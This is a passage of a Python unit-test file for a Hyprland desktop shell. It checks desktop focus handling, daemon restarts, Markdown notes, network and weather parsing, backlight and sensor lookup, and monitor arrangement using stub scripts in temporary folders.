        self.assertEqual(run_qml(code, f"(root.panelEvent('activespecial', 'special:notes,DP-1'), {panel % 1}, asked)"), ["gone", "worker"])
        self.assertEqual(run_qml(code, f"(root.panelEvent('activespecial', 'special:notes,DP-1'), root.panelEvent('activespecial', ',DP-1'), {panel % 1}, asked)"), ["gone", *front])

    def test_the_keyboard_waits_for_the_button(self):
        # Hyprland releases the buttons for a layer that takes the keyboard: no drag ever began.
        code = "let runs = 0; const root = {}, WidgetState = {galleryZone: ''}, win = {held: true, wanted: false}, taking = {begin: () => runs++};\n" + qml("ui/desktop/DesktopLayer.qml", "take")
        self.assertEqual(run_qml(code, "(root.take(), [runs, win.wanted])"), [0, True])
        self.assertEqual(run_qml(code, "(win.held = false, root.take(), [runs, win.wanted])"), [1, False])
        self.assertEqual(run_qml(code, "(win.held = false, WidgetState.galleryZone = 'desktop', root.take(), [runs, win.wanted])"), [0, False])

    def test_a_click_on_the_desktop_outlives_late_news(self):
        # A window opened and the desktop was clicked while the shell was busy: it heard of the window last.
        code = "const root = {desktopFocused: true, taking: true};\n" + qml("services/DesktopFiles.qml", "windowActive")
        self.assertIs(run_qml(code, "(root.windowActive(true), root.desktopFocused)"), True)
        self.assertIs(run_qml(code, "(root.taking = false, root.windowActive(true), root.desktopFocused)"), False)
        self.assertIs(run_qml(code, "(root.clicked = true, root.windowActive(true), root.clicked)"), True)
        self.assertIs(run_qml(code, "(root.clicked = true, root.taking = false, root.windowActive(true), root.clicked)"), False)
        self.assertIs(run_qml(code, "(root.desktopFocused = false, root.windowActive(false), root.desktopFocused)"), True)

    def test_the_desktop_asks_until_hyprland_has_heard(self):
        # "active" from before a window opened ended it at once, and Cmd+V went to the window.
        code = """const root = {}, draw = () => root.draw(); let stopped = false, drawn = 0, tries = 0, frames = 0, leftOver = false; const stop = () => { stopped = true }, restart = () => {};
            const stage = {Window: {active: true, window: {update: () => drawn++}}};
        """ + qml("ui/desktop/DesktopLayer.qml", "begin", "look", "draw")
        self.assertEqual(run_qml(code, "(root.begin(), root.look(true), frames = 1, root.look(true), [stopped, drawn])"), [False, 3])
        self.assertIs(run_qml(code, "(root.begin(), frames = 2, root.look(true), stopped)"), True)
        self.assertIs(run_qml(code, "(root.begin(), root.look(false), root.look(true), stopped)"), True, "it lost it, and has it again")
        self.assertIs(run_qml(code, "(stage.Window.active = false, root.begin(), root.look(true), stopped)"), True)
        self.assertEqual(run_qml(code, "(root.begin(), [1, 2, 3, 4, 5, 6, 7, 8].map(() => (root.look(true), stopped)))"), [False] * 7 + [True], "no frame comes")

    def test_several_files_are_one_step_for_undo(self):
        code = "const asked = [], root = {targetsOf: () => ['/d/a', '/d/b'], fileCommand: (...a) => asked.push(a)};\n" + qml("services/DesktopFiles.qml", "handle")
        self.assertEqual(run_qml(code, "(root.handle('duplicate', {}), root.handle('compress', {}), asked)"), [["duplicate", ["/d/a", "/d/b"]], ["compress", ["/d/a", "/d/b"]]])

    def test_a_resumed_timer_shows_its_own_time(self):
        code = "let clock = 600000; const Date = {now: () => clock}, root = {now: 0, commit: () => {}, find: () => root.t, t: {running: false, left: 120}};\n" + qml("rosa/services/Timers.qml", "resume")
        self.assertEqual(run_qml(code, "(root.resume(1), (root.t.endsAt - root.now) / 1000)"), 120)


class KeepRunning(unittest.TestCase):
    """hypr/keep-running.sh, which starts the daemon that locks before sleep again."""

    def run_it(self, body, session=True):
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        home = Path(folder.name)
        (home / ".local/bin").mkdir(parents=True)
        (home / "bin").mkdir()
        if session:
            (home / "run/hypr/x").mkdir(parents=True)
        for path, text in ((home / ".local/bin/daemon", body), (home / "bin/sleep", 'echo "$1" >> "$HOME/slept"')):
            path.write_text("#!/bin/sh\n" + text + "\n")
            path.chmod(0o755)
        (home / "run").mkdir(exist_ok=True)
        env = dict(os.environ, HOME=str(home), PATH=f"{home}/bin:{os.environ['PATH']}", XDG_RUNTIME_DIR=str(home / "run"), HYPRLAND_INSTANCE_SIGNATURE="x")
        done = subprocess.run(["sh", str(REPO / "hypr/keep-running.sh"), "daemon"], env=env, capture_output=True, text=True, timeout=30)
        read = lambda name: (home / name).read_text().split() if (home / name).exists() else []
        return done.returncode, len(read("runs")), read("slept")

    COUNT = 'echo x >> "$HOME/runs"; n=$(grep -c x "$HOME/runs")\n'

    def test_a_crash_and_a_kill_are_followed_by_another_start(self):
        self.assertEqual(self.run_it(self.COUNT + '[ $n -eq 1 ] && exit 134; [ $n -eq 2 ] && kill -KILL $$; exit 0'), (0, 3, ["1", "2"]))

    def test_one_that_cannot_run_is_tried_less_often(self):
        self.assertEqual(self.run_it(self.COUNT + "[ $n -eq 9 ] && exit 0; exit 1")[2], ["1", "2", "4", "8", "16", "32", "60", "60"])

    def test_a_meant_end_and_a_logout_end_it(self):
        self.assertEqual(self.run_it(self.COUNT + "exit 0"), (0, 1, []))
        self.assertEqual(self.run_it(self.COUNT + "exit 1", session=False), (0, 1, []))


class HalfTypedTask(unittest.TestCase):
    def test_kept_when_the_field_goes(self):
        source = (REPO / "overlay/ui/widgets/types/TasksWidget.qml").read_text(encoding="utf-8")
        away = re.search(r"onActiveFocusChanged: {(.*?)\n {16}}", source, re.S)[1]
        gone = re.search(r"Component.onDestruction: {(.*?)\n    }", source, re.S)[1]
        code = "const added = [], TasksState = {addTask: t => t && added.push(t)}, WidgetState = {}, newInput = {text: '', activeFocus: false}, root = {};\n" \
               + qml("ui/widgets/types/TasksWidget.qml", "closeEditor", "commit") + f"\nconst away = () => {{ {away} }}, gone = () => {{ {gone} }}, type = t => {{ root.adding = true; newInput.text = t }};"
        self.assertEqual(run_qml(code, "(() => { type('milk'); away(); away(); type('eggs'); gone(); type('no'); root.closeEditor(); away(); return added })()"), ["milk", "eggs"])


class NotesOfAVault(unittest.TestCase):
    """island-shelf/VaultShelf.qml: rich text that would write a note another way."""
    CODE = "const root = {}; let sourceMode = false; const editor = {text: '', raw: '', getText: () => editor.raw};\n%s\nconst {written, plain} = root;\n" \
           "const same = (note, rich) => { editor.text = rich; return plain(written()) === plain(note) };"

    def ask(self, expression):
        return run_qml(self.CODE % qml("island-shelf/VaultShelf.qml", "written", "plain"), expression)

    def test_which_notes_stay_text(self):
        # What Qt 6.12 makes of each note.
        changed = [("Milk\nEggs\n", "Milk Eggs\n\n"), ("\\#todo buy\n", "\\#todo buy\n\n"), ("one  \ntwo\n", "one\n\ntwo\n\n"), ("a\\\nb", "a\n\nb\n")]
        kept = [("#todo buy\n", "\\#todo buy\n\n"), ("# T\nText\n", "# T\n\nText\n\n"), ("1. a\n2. b\n", "1.  a\n2.  b\n"), ("| a | b |\n|---|---|\n| 1 | 2 |\n", "\n|a|b|\n|-|-|\n|1|2|\n\n"),
                ("- [ ] a\n    - b\n", "- [ ] a\n  - b\n"), ("w " * 60 + "\n", "w " * 40 + "\n" + "w " * 20 + "\n\n"), ("- " + "w " * 50 + "\n- b\n", "- " + "w " * 39 + "\n  " + "w " * 11 + "\n- b\n")]
        self.assertEqual(self.ask(f"{json.dumps(changed + kept)}.map(n => same(...n))"), [False] * len(changed) + [True] * len(kept))

    def test_only_the_lines_that_rich_text_broke_are_joined(self):
        a, b = "a" * 70, "b" * 20
        text = f"{a}\n{b}\n{b}\n\n```\n{a}\n{b}\n```\n- {a} \n  {b}\n- {a}\n> {a}\n> {b}\n\n|{a}|\n|-|\n# {a}\n{b}\n"
        self.assertEqual(self.ask(f"(() => {{ editor.text = {json.dumps(text)}; return written() }})()"),
                         f"{a} {b}\n{b}\n\n```\n{a}\n{b}\n```\n- {a} {b}\n- {a}\n> {a}\n> {b}\n\n|{a}|\n|-|\n# {a}\n{b}\n")

    def test_typed_breaks_stay(self):
        a, b = "word " * 14 + "end", "next " * 15 + "last"
        raw = f"one {a}\u2028two {b} {b}\u2028three\u2029[ x ] {a}\u2028more"
        # As Qt 6.12 writes it: after a typed break it breaks where it likes.
        rich = f"one {a}\ntwo\n{b}\n{b}\nthree\n\n- [x] [ x ] {a}\n  more\n"
        self.assertEqual(self.ask(f"(() => {{ editor.raw = {json.dumps(raw)}; editor.text = {json.dumps(rich)}; return written() }})()"),
                         f"one {a}\ntwo {b} {b}\nthree\n\n- [x] [ x ] {a}\n  more\n")

    def test_typed_breaks_after_what_looks_like_something_else(self):
        long = "words " * 13 + "more"
        for raw, rich, wanted in (("Hallo|24. Dezember|Text dazu", "Hallo\n24. Dezember\nText dazu", None), ("Steps|3) milk|two|three", "Steps\n3) milk\ntwo\nthree", None),
                                  (f"Said:|> {long} and so on|next|last", f"Said:\n> {long}\nand so on\nnext\nlast", f"Said:\n> {long}\nand so on\nnext\nlast"),
                                  ("a@second|more", "- a\n\n  second\u2028more", "- a\n\n  second\n  more")):
            raw = raw.replace("|", "\u2028").replace("@", "\u2029")
            self.assertEqual(self.ask(f"(() => {{ editor.raw = {json.dumps(raw)}; editor.text = {json.dumps(rich)}; return written() }})()"), wanted or rich)

    def test_tags_have_no_backslash(self):
        pairs = {"\\#todo buy": "#todo buy", "\\##x": "##x", "\\# not a heading": "\\# not a heading", "\\### nor this": "\\### nor this", "\\#": "\\#",
                 "\\\\#typed with one": "\\\\#typed with one", "\\\\\\#x": "\\\\#x", "```\n\\#x\n```\n\\#y": "```\n\\#x\n```\n#y"}
        self.assertEqual(self.ask(f"{json.dumps(list(pairs))}.map(t => {{ editor.text = t; return written() }})"), list(pairs.values()))

    def test_lists_that_rich_text_takes_apart(self):
        notes = ["1. a\n   - b\n", "10. a\n\n    more\n\n    * b\n", "- a\n    ```\n    x\n    ```\n", "1. a\n   1. b\n", "- a\n  1. b\n- c\n", "1. a\n2. b\n\n- c\n", "- a\n    - b\n"]
        self.assertEqual(run_qml("const root = {};\n" + qml("island-shelf/VaultShelf.qml", "needsSource"), f"{json.dumps(notes)}.map(root.needsSource)"),
                         [True] * 3 + [False] * 4)


class ResourceParse(unittest.TestCase):
    HEAD = "Inter-|   Receive  |  Transmit\n face |bytes packets |bytes\n"

    def traffic(self, **devices):
        rows = "".join(f"{n.replace('_', '-')}: {rx} 1 0 0 0 0 0 0 {tx} 1 0 0 0 0 0 0\n" for n, (rx, tx) in devices.items())
        return js("ResourceParse.js", f"(()=>{{const t=traffic({json.dumps(self.HEAD + rows)});return [t.rx,t.tx]}})()")

    def test_a_tunnel_is_not_counted_on_top_of_its_link(self):
        self.assertEqual(self.traffic(lo=(9, 9), wlan0=(100, 10), tun0=(90, 9), docker0=(5, 5), br_12ab=(5, 5), enp0s20f0u1=(7, 3)), [107, 13])

    def test_only_virtual_ones(self):
        self.assertEqual(self.traffic(lo=(9, 9), tun0=(90, 8)), [90, 8])


class WeatherCache(unittest.TestCase):
    def view(self, age_hours, fahrenheit="false"):
        return js("WeatherCache.js", f"""(()=>{{const at=Date.UTC(2026,11,23,9,10);const time=[],temps=[];
            for(let d=23;d<30;d++)for(let h=0;h<24;h++){{time.push('2026-12-'+d+'T'+String(h).padStart(2,'0')+':00');temps.push((d-23)*100+h)}}
            const days=[23,24,25,26,27,28,29].map(d=>'2026-12-'+d);
            const json={{utc_offset_seconds:3600,current:{{time:'2026-12-23T10:00',temperature_2m:5.5,apparent_temperature:4,relative_humidity_2m:70,wind_speed_10m:3,weather_code:2,is_day:1}},
              hourly:{{time:time,temperature_2m:temps,weather_code:temps.map(()=>3),is_day:temps.map(()=>0)}},
              daily:{{time:days,weather_code:days.map(()=>1),temperature_2m_max:days.map((_,i)=>i),temperature_2m_min:days.map(()=>0),sunrise:days.map(d=>d+'T08:3'+d.slice(-1)),sunset:days.map(d=>d+'T17:50')}}}};
            return view(json,at,at+{age_hours}*3600000,{fahrenheit})}})()""")

    def test_a_fresh_answer_shows_the_measured_values(self):
        fresh = self.view(0)
        self.assertEqual((fresh["temp"], fresh["code"], fresh["isDay"]), (5.5, 2, True))
        self.assertEqual([h["temp"] for h in fresh["hourly"]], [10, 11, 12, 13, 14, 15])
        self.assertEqual((len(fresh["forecast"]), fresh["sunrise"]), (7, "08:33"))

    def test_an_old_answer_shows_the_forecast_for_now(self):
        old = self.view(20)  # the next day, 6:10 local time
        self.assertEqual((old["temp"], old["code"], old["isDay"]), (106, 3, False))
        self.assertEqual(old["hourly"][0]["time"], "2026-12-24T06:00")
        self.assertEqual((old["forecast"][0]["date"], old["sunrise"]), ("2026-12-24", "08:34"))

    def test_fahrenheit(self):
        fresh, old = self.view(0, "true"), self.view(20, "true")
        self.assertEqual((round(fresh["temp"], 2), round(fresh["feelsLike"], 2), fresh["humidity"], fresh["wind"]), (41.9, 39.2, 70, 3))
        self.assertEqual([h["temp"] for h in fresh["hourly"]], [50, 52, 54, 55, 57, 59])  # rounded once, from 10 to 15 degrees
        self.assertEqual([(d["tempMax"], d["tempMin"]) for d in fresh["forecast"]][:3], [(32, 32), (34, 32), (36, 32)])
        self.assertEqual(round(old["temp"], 1), 222.8)  # of 106

    def test_after_midnight_today_is_the_new_day(self):
        code = '''(()=>{const day=d=>'2026-12-'+d,time=[];for(const d of [30,31])for(let h=0;h<24;h++)time.push(day(d)+'T'+String(h).padStart(2,'0')+':00');
            const at=Date.UTC(2026,11,30,22,30),two=[30,31].map(day);
            const json={utc_offset_seconds:3600,current:{time:day(30)+'T23:30',temperature_2m:5},hourly:{time:time,temperature_2m:time.map(()=>1),weather_code:time.map(()=>1),is_day:time.map(()=>0)},
              daily:{time:two,weather_code:[1,1],temperature_2m_max:[1,2],temperature_2m_min:[0,0]}};
            const w=view(json,at,at+55*60000);return [w.temp,w.hourly[0].time,w.forecast[0].date]})()'''
        self.assertEqual(js("WeatherCache.js", code), [5, "2026-12-31T00:00", "2026-12-31"])

    def test_too_old_or_from_the_future(self):
        self.assertIsNone(self.view(49))
        self.assertIsNone(self.view(-3))


class NetworkStatus(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.tool = load(SERVICES / "network-status.py", "network_status")

    def device(self, name, kind, state="100 (connected)", v4="4 (full)", route=None, **more):
        lines = [f"GENERAL.DEVICE:{name}", f"GENERAL.TYPE:{kind}", f"GENERAL.STATE:{state}",
                 f"GENERAL.CONNECTION:{more.get('connection', 'Home: 5G')}", "GENERAL.CON-UUID:u-1",
                 f"GENERAL.IP4-CONNECTIVITY:{v4}", "GENERAL.IP6-CONNECTIVITY:1 (none)", "GENERAL.HWADDR:AA:BB"]
        if kind == "ethernet":
            lines.append(f"WIRED-PROPERTIES.CARRIER:{more.get('carrier', 'on')}")
        lines += ["IP4.ADDRESS[1]:192.168.1.5/24", "IP4.GATEWAY:192.168.1.1", "IP4.DNS[1]:1.1.1.1", "IP4.DNS[2]:9.9.9.9",
                  "IP4.ROUTE[1]:dst = 192.168.1.0/24, nh = 0.0.0.0, mt = 5"]
        if route is not None:
            lines.append(f"IP4.ROUTE[2]:dst = 0.0.0.0/0, nh = 192.168.1.1, mt = {route}")
        return "\n".join(lines) + "\n\n"

    def snapshot(self, *devices, radio="enabled\n", physical=("eth0", "eth1")):
        with tempfile.TemporaryDirectory() as tmp:
            for name in physical:
                (Path(tmp) / name / "device").mkdir(parents=True)
                (Path(tmp) / name / "speed").write_text("1000\n")
            return self.tool.snapshot("".join(devices), radio, Path(tmp))

    def test_wifi_only(self):
        s = self.snapshot(self.device("wlp0s20f3", "wifi", route=600), self.device("lo", "loopback"))
        self.assertEqual((s["radio"], s["adapter"], s["links"], s["ethernet"], s["primary"]), (True, True, [], None, "wifi"))
        self.assertEqual(s["wifi"], dict(device="wlp0s20f3", connected=True, failed=False, busy=False, limited=False))

    def test_a_dock_wins_by_its_metric(self):
        s = self.snapshot(self.device("wlan0", "wifi", route=600), self.device("eth1", "ethernet", route=100, connection="Dock"),
                          self.device("eth0", "ethernet", "20 (unavailable)", carrier="off"))
        self.assertEqual(s["primary"], "ethernet")
        self.assertEqual(s["ethernet"], dict(device="eth1", connection="Dock"))
        self.assertEqual([d["device"] for d in s["links"]], ["eth1", "eth0"])
        first = s["links"][0]
        self.assertEqual((first["dns"], first["ip"], first["speed"], first["carrier"]), ("1.1.1.1, 9.9.9.9", "192.168.1.5/24", "1000 Mbps", True))
        self.assertFalse(s["links"][1]["managed"])

    def test_wired_without_internet_and_a_better_wifi(self):
        s = self.snapshot(self.device("wlan0", "wifi", route=600), self.device("eth0", "ethernet", v4="3 (limited)", route=20100))
        self.assertTrue(s["links"][0]["limited"])
        self.assertEqual(s["primary"], "wifi")

    def test_vpn_over_wifi_and_container_links(self):
        s = self.snapshot(self.device("tun0", "tun", route=50), self.device("wlan0", "wifi"),
                          self.device("veth1", "ethernet", "100 (connected (externally))"))
        self.assertEqual((s["primary"], s["ethernet"], s["links"]), ("wifi", None, []))

    def test_no_wifi_device_and_no_network_manager(self):
        s = self.snapshot(self.device("eth0", "ethernet", route=100), radio="disabled\n")
        self.assertEqual((s["radio"], s["adapter"], s["wifi"], s["primary"]), (False, False, None, "ethernet"))
        nothing = dict(radio=False, adapter=False, links=[], wifi=None, ethernet=None, primary="offline")
        self.assertEqual(self.snapshot(radio=""), nothing)
        with tempfile.TemporaryDirectory() as empty:
            done = subprocess.run([sys.executable, str(SERVICES / "network-status.py")], env=dict(os.environ, PATH=empty), capture_output=True, text=True)
            self.assertEqual(json.loads(done.stdout), nothing)

    def test_one_run_asks_nmcli_twice_in_plain_english(self):
        with tempfile.TemporaryDirectory() as tmp:
            fake = Path(tmp) / "nmcli"
            fake.write_text('#!/bin/sh\necho "$LC_ALL $*" >> "$LOG"\n[ "$1" = radio ] && echo enabled\nexit 0\n')
            fake.chmod(0o755)
            log = Path(tmp) / "log"
            env = dict(os.environ, PATH=f"{tmp}:/usr/bin:/bin", LOG=str(log), LC_ALL="es_ES.UTF-8")
            done = subprocess.run([sys.executable, str(SERVICES / "network-status.py")], env=env, capture_output=True, text=True)
            self.assertTrue(json.loads(done.stdout)["radio"], done.stderr)
            calls = log.read_text().splitlines()
            self.assertEqual(len(calls), 2)
            self.assertTrue(all(c.startswith("C ") for c in calls), calls)


class Backlight(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        old = os.environ.get("XDG_RUNTIME_DIR")
        os.environ["XDG_RUNTIME_DIR"] = self.tmp.name
        self.addCleanup(lambda: os.environ.pop("XDG_RUNTIME_DIR") if old is None else os.environ.update(XDG_RUNTIME_DIR=old))
        self.tool = load(REPO / "overlay/tools/brightness.py", "brightness_tool")
        self.sys = Path(self.tmp.name) / "backlight"

    def panel(self, name, kind="raw", top="24000", now="12000"):
        d = self.sys / name
        d.mkdir(parents=True)
        for file, text in (("type", kind), ("max_brightness", top), ("brightness", now)):
            (d / file).write_text(text + "\n")
        return d

    def test_choice(self):
        self.assertIsNone(self.tool.backlight(self.sys))
        self.panel("acpi_video0", "firmware")
        self.assertEqual(self.tool.backlight(self.sys).name, "acpi_video0")
        self.panel("amdgpu_bl1")
        self.assertEqual(self.tool.backlight(self.sys).name, "amdgpu_bl1")
        self.panel("a_dead_one", top="0")
        self.panel("intel_backlight")
        self.assertEqual(self.tool.backlight(self.sys).name, "intel_backlight")

    def test_reading_starts_no_process(self):
        self.tool.run = lambda args: self.fail(args)
        self.assertEqual(self.tool.read(self.panel("intel_backlight", now="12100")), {"available": True, "value": 50, "backend": "backlight"})


class CpuTempPath(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.sys = Path(self.tmp.name)

    def put(self, path, text):
        file = self.sys / "class" / path
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text(text + "\n")

    def found(self):
        out = subprocess.run(["sh", str(REPO / "overlay/tools/cpu-temp-path.sh"), str(self.sys)], capture_output=True, text=True, check=True)
        self.assertEqual(out.stderr, "")
        return out.stdout.strip().replace(str(self.sys) + "/class/", "")

    def test_intel_amd_and_neither(self):
        self.assertEqual(self.found(), "")
        self.put("thermal/thermal_zone0/type", "acpitz")
        self.put("thermal/thermal_zone0/temp", "40000")
        self.assertEqual(self.found(), "thermal/thermal_zone0/temp")
        self.put("hwmon/hwmon0/name", "nvme")
        self.put("hwmon/hwmon3/name", "k10temp")
        self.put("hwmon/hwmon3/temp1_input", "51000")
        self.assertEqual(self.found(), "hwmon/hwmon3/temp1_input")
        self.put("thermal/thermal_zone5/type", "x86_pkg_temp")
        self.put("thermal/thermal_zone5/temp", "52000")
        self.assertEqual(self.found(), "thermal/thermal_zone5/temp")

    def test_a_sensor_that_does_not_answer_is_passed_over(self):
        self.put("thermal/thermal_zone1/type", "TCPU")
        self.put("thermal/thermal_zone1/temp", "0")
        self.put("thermal/thermal_zone2/type", "x86_pkg_temp")
        self.put("thermal/thermal_zone2/temp", "47000")
        self.assertEqual(self.found(), "thermal/thermal_zone2/temp")


class DisplayMenu(unittest.TestCase):
    def menu(self, monitors, session=None, files=None, fan="auto"):
        with tempfile.TemporaryDirectory() as tmp:
            home, runtime = Path(tmp) / "home", Path(tmp) / "run"
            binaries = home / ".local/share/quickintosh/bin"
            scripts = home / ".config/quickintosh/hypr"
            for d in (binaries, scripts, runtime):
                d.mkdir(parents=True)
            log = Path(tmp) / "log"
            (binaries / "hyprctl").write_text(f"#!/bin/sh\necho hyprctl >> '{log}'\ncat <<'EOF'\n{json.dumps(monitors)}\nEOF\n")
            (scripts / "power-profile.sh").write_text(f"#!/bin/sh\necho power-profile.sh >> '{log}'\necho performance\n")
            for f in (binaries / "hyprctl", scripts / "power-profile.sh"):
                f.chmod(0o755)
            (home / ".config/quickintosh/fan-curve.json").write_text(json.dumps({"mode": fan}))
            (home / ".config/quickintosh/shell-config.json").write_text(json.dumps({"session": session or {}}))
            for name, text in (files or {}).items():
                (runtime / name).write_text(text)
            out = subprocess.run(["bash", str(PLUGINS / "display-menu.sh")], env=dict(os.environ, HOME=str(home), XDG_RUNTIME_DIR=str(runtime)),
                                 capture_output=True, text=True, timeout=30)
            self.assertEqual(out.returncode, 0, out.stderr)
            return {i.get("label", ""): i for i in json.loads(out.stdout)}, log.read_text().split()

    PANEL = {"name": "eDP-1", "width": 1920, "height": 1080, "refreshRate": 60.033}

    def test_the_state_files_answer_without_a_script(self):
        items, started = self.menu([self.PANEL], {"nightShiftSchedule": "sun", "keepAwake": True},
                                   {"quickintosh-power-mode": "eco\n", "quickintosh-fan-state.json": '{"temp_c": 51.4, "mode": "auto"}'})
        self.assertEqual(started, ["hyprctl"])
        self.assertTrue(items["Low Power Mode"]["checked"])
        self.assertFalse(items["Cooler Boost"]["checked"])
        self.assertTrue(items["Night Shift: Sunset to Sunrise"]["checked"])
        self.assertTrue(items["Keep Awake"]["checked"])
        self.assertEqual(items["Energy & Cooling"]["detail"], "51°C")

    def test_without_state_files(self):
        items, started = self.menu([self.PANEL], fan="max")
        self.assertEqual(sorted(started), ["hyprctl", "power-profile.sh"])
        self.assertTrue(items["High Power Mode"]["checked"])
        self.assertTrue(items["Cooler Boost"]["checked"])
        self.assertFalse(items["Night Shift: Sunset to Sunrise"]["checked"])

    def test_an_external_monitor_is_listed_and_the_panel_described(self):
        dock = {"name": "DP-3", "model": "DELL U2720Q", "width": 3840, "height": 2160, "refreshRate": 59.997}
        items, _ = self.menu([dock, self.PANEL])
        self.assertIn("DELL U2720Q: 3840×2160 · 60 Hz", items)
        self.assertEqual(items["Display"]["detail"], "1920×1080 · 60 Hz")
        self.assertIn("60 Hz (Smooth)", items)
        self.assertNotIn("60 Hz (Smooth)", self.menu([dock])[0])


class DisplayArrangement(unittest.TestCase):
    """overlay/tools/display-manager.py against a hyprctl that keeps what it is told."""
    def setUp(self):
        spec = importlib.util.spec_from_file_location("display_manager", REPO / "overlay/tools/display-manager.py")
        self.dm = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(self.dm)
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.dm.ROOT = Path(folder.name)
        self.dm.subprocess = mock.Mock()  # the watchdog
        self.dm.ctl = self.ctl
        self.dm.lid_closed = lambda: self.lid
        self.lid, self.applied, self.live = False, 0, {}
        self.plug("eDP-1", 0)
        self.plug("DP-1", 1600, 2560, 1440)

    def plug(self, name, x, width=1920, height=1080, **more):
        self.live[name] = {"id": len(self.live), "name": name, "width": width, "height": height, "refreshRate": 60.0, "x": x, "y": 0, "scale": 1, "transform": 0, "disabled": False, **more}

    def ctl(self, *words):
        if words[0] == "monitors":
            return json.dumps(list(self.live.values()))
        self.applied += 1
        for line in words[1].splitlines():
            m = self.live[re.search(r'output="([^"]+)"', line)[1]]
            m["disabled"] = "disabled=true" in line
            for key, value in re.findall(r'(mode|position|scale|mirror)="?([^",})]*)', line):
                if key == "position" and value == "auto":
                    m["x"] = max((o["x"] + o["width"] for o in self.live.values() if o is not m and not o["disabled"]), default=0)
                elif key == "position":
                    m["x"], m["y"] = map(int, value.split("x"))
                if key == "scale":
                    m["scale"] = float(value)
                if key == "mirror":
                    m["mirrorOf"] = str(self.live[value]["id"]) if value else "none"  # as Hyprland says it
        return "ok"

    def save(self, **change):
        specs = [self.dm.spec(m) for m in self.dm.monitors()]
        for s in specs:
            s.update(change.get(s["output"].replace("-", ""), {}))
        token = self.dm.command({"action": "preview", "specs": specs})["pending"]["token"]
        self.dm.command({"action": "confirm", "token": token})
        return {s["output"]: s for s in json.loads((self.dm.ROOT / "saved.json").read_text())["specs"]}

    def restore(self):
        self.applied = 0
        self.dm.command({"action": "restore"})
        return self.applied

    def test_a_mirror_is_known_by_the_name_of_the_other(self):
        self.live["DP-1"]["mirrorOf"] = "0"
        self.assertEqual({s["output"]: s["mirror"] for s in map(self.dm.spec, self.dm.monitors())}, {"eDP-1": "", "DP-1": "eDP-1"})
        self.save()
        self.assertEqual(self.live["DP-1"]["mirrorOf"], "0")

    def test_the_panel_under_a_closed_lid_is_not_saved_as_off(self):
        self.lid = self.live["eDP-1"]["disabled"] = True
        self.live["DP-1"]["x"] = 1920
        saved = self.save(DP1={"scale": 2})["eDP-1"]
        self.assertEqual((saved["disabled"], saved["mode"], saved["position"]), (False, "preferred", "auto"))
        self.assertEqual(self.restore(), 0)
        self.lid = self.live["eDP-1"]["disabled"] = False
        self.assertEqual(self.restore(), 0)
        del self.live["DP-1"]
        self.assertEqual((self.restore(), self.live["eDP-1"]["disabled"]), (0, False))

    def test_an_earlier_arrangement_of_the_panel_is_kept(self):
        self.save(eDP1={"scale": 1.5})
        self.lid = self.live["eDP-1"]["disabled"] = True
        saved = self.save(DP1={"position": "0x0"})
        self.assertEqual((saved["eDP-1"]["scale"], saved["eDP-1"]["disabled"], saved["eDP-1"]["position"]), (1.5, False, "auto"))
        self.assertEqual((self.restore(), self.live["eDP-1"]["disabled"]), (0, True), "the lid is still closed")
        self.lid = False
        self.assertEqual((self.restore(), self.live["eDP-1"]["disabled"], self.live["eDP-1"]["scale"]), (1, False, 1.5))
        self.assertEqual(self.restore(), 0, "a place that Hyprland chose is no difference")

    def test_a_panel_switched_off_by_choice_stays_off(self):
        self.assertTrue(self.save(eDP1={"disabled": True})["eDP-1"]["disabled"])
        self.live["eDP-1"]["disabled"] = False
        self.assertEqual((self.restore(), self.live["eDP-1"]["disabled"]), (1, True))

    def test_other_displays_are_another_arrangement(self):
        self.save(DP1={"position": "0x0"}, eDP1={"position": "2560x0"})
        self.live["DP-1"]["x"] = 1600
        self.assertEqual((self.restore(), self.live["DP-1"]["x"]), (1, 0))
        self.plug("HDMI-A-1", 5000)
        self.live["DP-1"]["x"] = 1600
        self.assertEqual(self.restore(), 0)

    def test_a_mirror_of_the_closed_panel(self):
        self.save(DP1={"mirror": "eDP-1"})
        self.lid = True
        self.assertEqual((self.restore(), self.live["DP-1"]["mirrorOf"], self.live["eDP-1"]["disabled"]), (1, "none", False),
                         "the panel is left to macos-displays.lua, which switches it on again too")

    def test_no_two_displays_at_one_place_when_the_lid_opens(self):
        self.lid = self.live["eDP-1"]["disabled"] = True
        self.live["DP-1"]["x"] = 0
        self.save(DP1={"scale": 2})
        self.lid = self.live["eDP-1"]["disabled"] = False  # with the rule of hyprland.lua: 0x0
        self.assertEqual((self.restore(), self.live["eDP-1"]["x"], self.live["DP-1"]["x"]), (1, 2560, 0))
        self.assertEqual(self.restore(), 0)

    def test_only_the_panel_and_the_lid_closed(self):
        self.save(DP1={"disabled": True})
        self.live["DP-1"]["disabled"], self.lid = False, True
        self.assertEqual((self.restore(), self.live["DP-1"]["disabled"]), (0, False))

    def test_the_scale_that_was_asked_for_is_the_one_in_use(self):
        """1.15 becomes 1.2 on a panel of 1920x1080, and hyprctl tells 0.83 for 0.8333: neither is a reason to switch again."""
        for asked, used in ((1.15, 1.2), (.85, .83), (.8333333333333334, .83), (1.25, 1.25)):
            self.save(eDP1={"scale": asked})
            self.live["eDP-1"]["scale"] = used
            self.assertEqual(self.restore(), 0, asked)
        self.live["eDP-1"]["scale"] = 1
        self.assertEqual(self.restore(), 1)

    def test_both_files_round_a_scale_alike(self):
        asked = [n / 20 for n in range(10, 81)] + [.83, 1.67]
        for width, height in ((1920, 1080), (2880, 1800), (3840, 2160), (1366, 768), (2560, 1440)):
            self.assertEqual(js("DisplayLayout.js", f"{asked}.map(s => effectiveScale({width}, {height}, s))"), [self.dm.effective_scale(width, height, s) for s in asked])

    def test_every_press_of_plus_or_minus_changes_the_scale(self):
        for width, height in ((1920, 1080), (2880, 1800), (3840, 2160), (1366, 768)):
            for direction, start in ((1, .5), (-1, 4)):
                steps = js("DisplayLayout.js", f"(() => {{ const seen = [{start}]; for (let i = 0; i < 90; i++) {{ const next = nextScale({width}, {height}, seen[seen.length - 1], {direction}); "
                                               "if (next === effectiveScale(%d, %d, seen[seen.length - 1])) break; seen.push(next) } return seen })()" % (width, height))
